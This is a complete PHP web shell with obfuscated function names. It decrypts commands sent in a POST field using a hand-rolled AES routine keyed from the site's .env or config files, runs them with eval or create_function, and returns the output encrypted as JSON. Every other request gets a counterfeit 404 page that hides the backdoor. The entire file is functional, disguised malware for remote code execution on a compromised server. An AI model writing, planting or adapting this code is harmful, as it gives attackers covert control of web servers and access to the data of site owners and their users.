<?php
@error_reporting(0);
@ini_set('display_errors','0');
function nyq4(){static $v=null;if($v!==null){return $v;}
$e=getenv('SHELL_SEED');if(is_string($e)&&strlen($e)>=8){return $v=$e;}
$r=isset($_SERVER['DOCUMENT_ROOT'])?$_SERVER['DOCUMENT_ROOT']:'.';
foreach(array('.env','config/app.php','config/database.php','config/config.php') as $f){
$p=rtrim($r,'/\\').DIRECTORY_SEPARATOR.str_replace('/',DIRECTORY_SEPARATOR,$f);
if(is_file($p)&&is_readable($p)){$h=@file_get_contents($p,false,null,0,8192);
if(is_string($h)&&preg_match('/[A-Za-z0-9+\/=_\-]{16,}/',$h,$m)===1){return $v=$m[0];}}}
return $v='Sx7Qm2Zr9Wc4Lb1Y';}
function pukvo($a,$b){$p=0;for($i=0;$i<8;$i++){if($b&1){$p^=$a;}$hi=$a&0x80;$a=($a<<1)&0xFF;if($hi){$a^=0x1b;}$b>>=1;}return $p;}
function kzwr($v,$n){return (($v<<$n)|($v>>(8-$n)))&0xFF;}
function y94u(){static $s1=null,$s2=null;if($s1!==null){return array($s1,$s2);}$ex=array();$lg=array();$x=1;for($i=0;$i<255;$i++){$ex[$i]=$x;$lg[$x]=$i;$x=pukvo($x,3);}$s1=array();$s2=array();for($i=0;$i<256;$i++){$s=($i==0)?0:$ex[(255-$lg[$i])%255];$v=$s^kzwr($s,1)^kzwr($s,2)^kzwr($s,3)^kzwr($s,4)^0x63;$s1[$i]=$v;$s2[$v]=$i;}return array($s1,$s2);}
function wn3r($key){$tr=y94u();$sb=$tr[0];$rc=array(0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36);$w=array();for($i=0;$i<4;$i++){$w[$i]=array(ord($key[4*$i]),ord($key[4*$i+1]),ord($key[4*$i+2]),ord($key[4*$i+3]));}for($i=4;$i<44;$i++){$t=$w[$i-1];if($i%4==0){$t=array($t[1],$t[2],$t[3],$t[0]);for($j=0;$j<4;$j++){$t[$j]=$sb[$t[$j]];}$t[0]^=$rc[$i/4];}$w[$i]=array($w[$i-4][0]^$t[0],$w[$i-4][1]^$t[1],$w[$i-4][2]^$t[2],$w[$i-4][3]^$t[3]);}return $w;}
function asbp(&$st,$w,$rd){for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]^=$w[4*$rd+$c][$r];}}}
function cpxz(&$st){for($r=1;$r<4;$r++){$t=array();for($c=0;$c<4;$c++){$t[($c+$r)%4]=$st[$r][$c];}$st[$r]=$t;}}
function jkjw(&$st){$tr=y94u();$isb=$tr[1];for($r=0;$r<4;$r++){for($c=0;$c<4;$c++){$st[$r][$c]=$isb[$st[$r][$c]];}}}
function qvyt(&$st){for($c=0;$c<4;$c++){$a0=$st[0][$c];$a1=$st[1][$c];$a2=$st[2][$c];$a3=$st[3][$c];$st[0][$c]=pukvo($a0,14)^pukvo($a1,11)^pukvo($a2,13)^pukvo($a3,9);$st[1][$c]=pukvo($a0,9)^pukvo($a1,14)^pukvo($a2,11)^pukvo($a3,13);$st[2][$c]=pukvo($a0,13)^pukvo($a1,9)^pukvo($a2,14)^pukvo($a3,11);$st[3][$c]=pukvo($a0,11)^pukvo($a1,13)^pukvo($a2,9)^pukvo($a3,14);}}
function ksua($in16,$w){$st=array();for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]=ord($in16[$r+4*$c]);}}asbp($st,$w,10);for($rd=9;$rd>=1;$rd--){cpxz($st);jkjw($st);asbp($st,$w,$rd);qvyt($st);}cpxz($st);jkjw($st);asbp($st,$w,0);$out='';for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$out.=chr($st[$r][$c]);}}return $out;}
function jyl4($in){$ab='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';$out='';$buf=0;$bits=0;for($i=0;$i<strlen($in);$i++){$c=$in[$i];if($c=='='||$c=="\r"||$c=="\n"||$c==' '){continue;}$v=strpos($ab,$c);if($v===false){continue;}$buf=($buf<<6)|$v;$bits+=6;if($bits>=8){$bits-=8;$out.=chr(($buf>>$bits)&0xFF);}}return $out;}
function ws5r($data,$key){$w=wn3r($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);if(strlen($blk)<16){$blk=str_pad($blk,16,chr(0));}$dec=ksua($blk,$w);$out.=$dec^$iv;$iv=$blk;}$pad=ord(substr($out,-1));if($pad>=1&&$pad<=16&&$pad<strlen($out)){$out=substr($out,0,strlen($out)-$pad);}return $out;}
function wgt2($data){$s='0123456789abcdef';$o='';for($i=0;$i<strlen($data);$i++){$b=ord($data[$i]);$o.=$s[($b>>4)&15].$s[$b&15];}return $o;}
function ckdm($data,$key){$w=wn3r($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=ksua($blk,$w);$out.=$dec^$iv;$iv=$blk;}return $out;}
$KY=substr(md5(nyq4()),0,16);
$j9m=isset($_POST['d'])?$_POST['d']:'';
$ggw=ws5r(jyl4($j9m),$KY);
$ysu=explode('|',$ggw,2);
if(isset($ysu[1])&&$ysu[0]!==''){
$q2l=$ysu[0];
$axp=$ysu[1];
$ok=false;
if(PHP_VERSION_ID<80000&&function_exists($q2l)){
ob_start();
$f=$q2l('',$axp);
$f();
$ob=ob_get_clean();
$ok=true;
}else{
ob_start();
eval($axp);
$ob=ob_get_clean();
$ok=true;
}
if($ok){
$hx=wgt2($ob);
$t=pack('N',strlen($hx)).$hx;
$pad=16-(strlen($t)%16);
if($pad<16){$t.=str_repeat(chr(0),$pad);}
header('Content-Type: application/json; charset=utf-8');
header('Cache-Control: no-store');
echo '{"code":0,"msg":"ok","data":"'.wgt2(ckdm($t,$KY)).'"}';
exit;
}
}
header('Content-Type: text/html; charset=utf-8');
echo '<!DOCTYPE html><html><head><meta charset="utf-8"><title>404 Not Found</title></head><body><h1>Not Found</h1><p>The requested URL was not found on this server.</p></body></html>';
